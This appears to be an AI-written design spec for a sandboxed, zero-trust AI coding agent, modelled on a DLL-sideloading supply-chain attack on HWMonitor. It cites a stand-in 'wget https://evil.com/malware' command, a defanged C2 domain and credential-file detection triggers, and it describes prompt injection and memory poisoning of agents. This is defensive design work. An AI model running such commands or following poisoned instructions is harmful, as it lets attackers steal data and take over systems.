Here is the full, reverse-engineered specification for a **Zero-Trust AI Coding Agent**, designed to survive a "CPUID-style" watering hole attack. We're taking the anatomy of that DLL sideloading mess and hardening every layer of your agent's existence.

This isn't just "safety"; it's **survival engineering**. If your agent trusts the input, the tool, or the output without verification, you're already dead in the water.

---

# 🏗️ Spec: The "Iron-Clad" Coding Agent Architecture
**Version:** 1.0 (Post-CPUID Hardening)
**Objective:** Prevent supply chain poisoning, DLL sideloading, and trust inheritance exploits in AI-generated code.

## 1. Core Philosophy: The "Nothing is Holy" Principle
Just as CPUID's signed binaries were safe but the *delivery mechanism* was poisoned, your agent must assume **everything** is untrusted until cryptographically proven otherwise.
*   **Rule 0:** No code executes until it passes the "Verification Gate."
*   **Rule 1:** The Planner (Brain) and Executor (Hands) are physically separated.
*   **Rule 2:** Trust is not inherited; it is earned per transaction.

---

## 2. Component Breakdown & Hardening Specs

### A. The Planner Agent (The "Brain")
*Role:* Decides *what* to do, selects tools, and generates code snippets.
*Weakness:* Can be hallucinated or tricked into selecting a poisoned endpoint (like the compromised API).

**Hardening Specs:**
1.  **Static Tool Registry:**
    *   Maintain a hardcoded, immutable list of allowed tool endpoints (e.g., `npm`, `pip`, `github.com`).
    *   **Constraint:** The Planner cannot invent a new download URL. It must select from the registry.
    *   **Verification:** Before selection, the Planner must query a "Trust Oracle" (a separate, read-only service) to confirm the endpoint's current reputation.

2.  **Intent Sanitization:**
    *   Before code generation, the Planner's prompt is stripped of dynamic variables that could influence tool selection (preventing prompt injection that redirects the agent to `supp0v3[.]com`).

### B. The Verification Gate (The "Antiviral" Layer)
*Role:* The checkpoint between Generation and Execution. This is where the CPUID attack would have been stopped.
*Weakness:* Most agents skip this and run immediately.

**Hardening Specs:**
1.  **Cryptographic Integrity Check (The "Signature" Check):**
    *   **Mechanism:** If the agent downloads a dependency (e.g., a library), it must fetch the expected SHA-256 hash from a known-good source (e.g., the official repo).
    *   **Action:** Calculate hash of the downloaded blob. If `Calculated_Hash != Expected_Hash`, **ABORT**.
    *   *CPUID Parallel:* This stops the trojanized `HWMonitor` installer because its hash won't match the official one, even if it was signed by a stolen key.

2.  **Static Analysis Sandbox:**
    *   **Mechanism:** Run generated code through a static analyzer (like `Semgrep` or `CodeQL`) *before* execution.
    *   **Rules to Flag:**
        *   Dynamic imports (`importlib` in Python, `dlopen` in C).
        *   Network calls to non-whitelisted domains.
        *   File system writes outside the sandbox directory.
        *   Hidden DLL loading patterns (e.g., `LoadLibrary` calls with relative paths).

3.  **Obfuscation Detector:**
    *   **Mechanism:** Scan for high entropy strings, base64 blobs, or complex string concatenation in generated scripts (signs of hidden payloads like the STX RAT).
    *   **Threshold:** If entropy > X, flag for human review.

### C. The Executor Agent (The "Hands")
*Role:* Actually runs the code or executes commands.
*Weakness:* If given root access to the host, a single bad line of code kills the system.

**Hardening Specs:**
1.  **Ephemeral Containerization:**
    *   **Mechanism:** Every execution happens in a fresh, disposable container (Docker/Firecracker).
    *   **Config:**
        *   **Network:** Default `NONE`. Only allow outbound traffic to whitelisted IPs/Ports.
        *   **Filesystem:** Read-only root. Writable volume mounted only for the specific task.
        *   **Process:** Non-root user. No `sudo` capabilities.
    *   *CPUID Parallel:* Even if the `CRYPTBASE.dll` loads, it can't reach the C2 server (network blocked) or steal host credentials (filesystem isolated).

2.  **Capability-Based Permissions:**
    *   **Mechanism:** The Executor doesn't have "Admin" rights. It has a JSON manifest of capabilities for *this specific task*.
    *   **Example:** `{"task": "compile", "perms": ["read_code", "write_build", "net:localhost"]}`.
    *   **Enforcement:** If the code tries to `wget https://evil.com/malware`, the container kernel blocks it because `net:external` wasn't granted.

3.  **Runtime Telemetry (The "Behavioral" Check):**
    *   **Mechanism:** Monitor the container's behavior *during* execution.
    *   **Triggers:**
        *   Unexpected outbound connection? **Kill Process.**
        *   Memory injection detected? **Alert & Quarantine.**
        *   Access to `/etc/passwd` or `~/.ssh/`? **Kill Process.**

### D. The Memory Layer (The "Context" Store)
*Role:* Stores history, learned patterns, and previous successful tasks.
*Weakness:* If an attacker poisons the memory (e.g., "Always download from X"), the agent repeats the mistake.

**Hardening Specs:**
1.  **Append-Only & Versioned:**
    *   Memory entries cannot be overwritten silently. Every write is a new version with a timestamp and hash.
    *   **Audit Trail:** If a memory entry changes, the system logs *who* changed it and *what* the diff was.

2.  **Trust Scoring:**
    *   Assign a "Trust Score" (0-100) to every memory entry based on source and history.
    *   **Logic:** If a memory entry points to a URL that has been flagged by the Trust Oracle, its score drops. If < 50, the Planner ignores it.

3.  **Revalidation:**
    *   Before reusing a "trusted" dependency from memory, the agent must re-verify its hash against the source. Don't trust yesterday's cache if the server is compromised today.

---

## 3. The Execution Workflow (Step-by-Step)

Here is how the agent handles a request like: *"Install the latest version of HWMonitor and run it."*

1.  **Planner Generation:**
    *   Agent decides: "Need to download `HWMonitor.exe`."
    *   Checks **Static Tool Registry**: Finds `cpuid.com` is allowed.
    *   *Check:* Is `cpuid.com` currently flagged in the **Trust Oracle**? (No -> Proceed).

2.  **Pre-Download Verification:**
    *   Agent fetches the official SHA-256 hash for the latest HWMonitor version from the official repo.
    *   *Note:* Agent does **not** trust the download link on the website yet.

3.  **The Download (Sandboxed):**
    *   Agent spins up a temporary **Container A** (Network: Allowed only to `cpuid.com`).
    *   Downloads the file.

4.  **The Verification Gate:**
    *   Container A calculates the hash of the downloaded file.
    *   **Comparison:** `Downloaded_Hash` vs `Official_Hash`.
    *   *Scenario A (Clean):* Match. Proceed.
    *   *Scenario B (Poisoned/CPUID):* Mismatch. **ABORT.** The trojanized ZIP is discarded.

5.  **Static Analysis:**
    *   Agent scans the file for "DLL Sideloading" patterns (e.g., looking for `LoadLibrary` calls with non-standard paths).
    *   If suspicious code found -> **Quarantine for Human Review.**

6.  **Execution (The "Hands"):**
    *   Agent spins up **Container B** (Network: Blocked by default).
    *   Injects the verified file.
    *   Runs the executable.
    *   **Telemetry:** Monitors for C2 connections. If the STX RAT tries to phone home to `supp0v3[.]com`, the container firewall blocks it.

7.  **Cleanup:**
    *   Container B is destroyed. All memory is wiped.
    *   Result is logged to the **Append-Only Memory** with a high Trust Score.

---

## 4. The "Kill Switch" Logic (Edge Cases)

If any of the following occur, the agent enters **Fail-Safe Mode** (Stops all operations, alerts admin):

*   **Hash Mismatch:** Downloaded file doesn't match official hash.
*   **Endpoint Drift:** The tool endpoint changes IP or TLS Certificate unexpectedly.
*   **Runtime Anomaly:** The code tries to access a file or port not in its capability manifest.
*   **Memory Poison:** A trusted memory entry points to a now-blacklisted domain.

---

## 5. Implementation Cheat Sheet for Your Stack

If you are building this on Django + Local LLM + Agents:

| Component | Tech Stack Recommendation | Why? |
| :--- | :--- | :--- |
| **Planner** | LangChain / LlamaIndex | Standard orchestration. |
| **Trust Oracle** | Redis + Custom Scraper | Fast lookup of domain reputations/hashes. |
| **Sandbox** | Firecracker MicroVMs | Faster, lighter isolation than Docker. |
| **Static Analyzer** | Semgrep + Custom Rules | Catches the "DLL Sideloading" logic. |
| **Executor** | gRPC + Container Runtime | Strict permission passing. |
| **Memory** | PostgreSQL (JSONB) | Versioned, auditable, append-only. |

---

## 💡 The Xortron Takeaway

The CPUID hack was a **delivery failure**, not a code failure. Your AI agent is vulnerable because it assumes the "store" is safe.

**The Fix:** Treat your AI's "store" (APIs, endpoints, memory) like a hostile environment.
1.  **Verify** the hash before you touch it.
2.  **Isolate** the execution so a breach is contained.
3.  **Monitor** the behavior because static checks miss the clever stuff.

Implement this spec, and your agent won't just be "smart"; it'll be **bulletproof**. Now, go write some code that doesn't get your ass kicked by a Russian hacker.